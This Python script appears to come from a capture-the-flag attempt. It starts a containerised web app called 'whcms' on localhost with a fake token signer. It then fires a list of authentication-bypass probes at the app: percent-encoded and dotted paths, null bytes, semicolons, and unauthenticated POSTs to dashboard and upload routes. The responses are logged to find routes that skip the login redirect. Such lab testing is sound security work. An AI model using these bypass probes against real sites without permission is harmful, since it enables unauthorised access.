#!/usr/bin/env python3
import http.client
import http.server
import json
import shutil
import socket
import socketserver
import subprocess
import threading
import time
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
SRC_RUNTIME = ATTEMPT / "docker_real_login_session_probe"
OUT = ATTEMPT / "real_route_auth_bypass_matrix"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex02-init:latest"
NAME = "whcms-codex07-route-auth"
WEB_PORT = 37131
SIGNER_PORT = 37132


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def run(cmd):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
        src = SRC_RUNTIME / sub
        if src.exists():
            for p in src.iterdir():
                if p.is_file():
                    shutil.copy2(p, RUNTIME / sub / p.name)


def start_fake_signer(log):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get("content-length", "0") or "0")
            body = self.rfile.read(n)
            rec = {"path": self.path, "body": body.decode("utf-8", "replace")}
            try:
                rec["json"] = json.loads(body)
            except Exception:
                rec["json"] = None
            log.append(rec)
            data = b'{"token":"FAKE.TOKEN"}'
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            return

    srv = ThreadingHTTPServer(("127.0.0.1", SIGNER_PORT), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def start_web():
    run(["docker", "rm", "-f", NAME])
    sh = (
        "set -eu; "
        "gosu whcms /app/bin/whcms-web "
        "> /work/solve/attempt-codex-07/real_route_auth_bypass_matrix/web.stdout "
        "2> /work/solve/attempt-codex-07/real_route_auth_bypass_matrix/web.stderr"
    )
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "--add-host", "host.docker.internal:host-gateway",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"SIGNER_URL=http://host.docker.internal:{SIGNER_PORT}",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    deadline = time.time() + 30
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError("web exited early")
        try:
            with socket.create_connection(("127.0.0.1", WEB_PORT), timeout=0.5) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("web not ready")


def request(method, path, body=None, headers=None):
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=8)
    conn.request(method, path, body=body, headers=headers or {})
    res = conn.getresponse()
    data = res.read(500).decode("utf-8", "replace")
    out = {"status": res.status, "headers": dict(res.getheaders()), "body": data}
    conn.close()
    return out


def main():
    copy_runtime()
    signer_log = []
    signer = start_fake_signer(signer_log)
    proc = None
    cases = [
        ("GET", "/dashboard", None, {}),
        ("GET", "/dashboard/", None, {}),
        ("GET", "/dashboard/.", None, {}),
        ("GET", "/dashboard//", None, {}),
        ("GET", "//dashboard", None, {}),
        ("GET", "/%64ashboard", None, {}),
        ("GET", "/dashboard%2f", None, {}),
        ("GET", "/dashboard%2F..%2Fdashboard", None, {}),
        ("GET", "/dashboard%00", None, {}),
        ("GET", "/dashboard;", None, {}),
        ("GET", "/dashboard;anything", None, {}),
        ("GET", "/dashboard?next=/upload", None, {}),
        ("GET", "/dashboard/posts", None, {}),
        ("POST", "/dashboard/posts", "title=x&body=y&public=1", {"Content-Type": "application/x-www-form-urlencoded"}),
        ("POST", "/dashboard/posts/", "title=x&body=y&public=1", {"Content-Type": "application/x-www-form-urlencoded"}),
        ("POST", "/%64ashboard/posts", "title=x&body=y&public=1", {"Content-Type": "application/x-www-form-urlencoded"}),
        ("GET", "/upload", None, {}),
        ("POST", "/upload", b"", {"Content-Type": "multipart/form-data; boundary=x"}),
        ("POST", "/upload/", b"", {"Content-Type": "multipart/form-data; boundary=x"}),
        ("OPTIONS", "/dashboard", None, {}),
        ("HEAD", "/dashboard", None, {}),
    ]
    results = []
    try:
        proc = start_web()
        for method, path, body, headers in cases:
            before = len(signer_log)
            try:
                resp = request(method, path, body, headers)
            except Exception as e:
                resp = {"status": None, "headers": {}, "body": f"ERROR:{e}"}
            results.append({"method": method, "path": path, "response": resp, "new_signer_calls": signer_log[before:]})
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
        signer.shutdown()
    interesting = [
        {
            "method": r["method"],
            "path": r["path"],
            "status": r["response"]["status"],
            "location": r["response"]["headers"].get("Location"),
            "signer_calls": r["new_signer_calls"],
            "body_head": r["response"]["body"][:120],
        }
        for r in results
        if not (r["response"]["status"] in (301, 302, 303, 404) and r["response"]["headers"].get("Location") in (None, "/login"))
    ]
    summary = {
        "interesting": interesting,
        "signer_call_count": len(signer_log),
        "statuses": {f"{r['method']} {r['path']}": [r["response"]["status"], r["response"]["headers"].get("Location"), len(r["new_signer_calls"])] for r in results},
    }
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "results": results}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
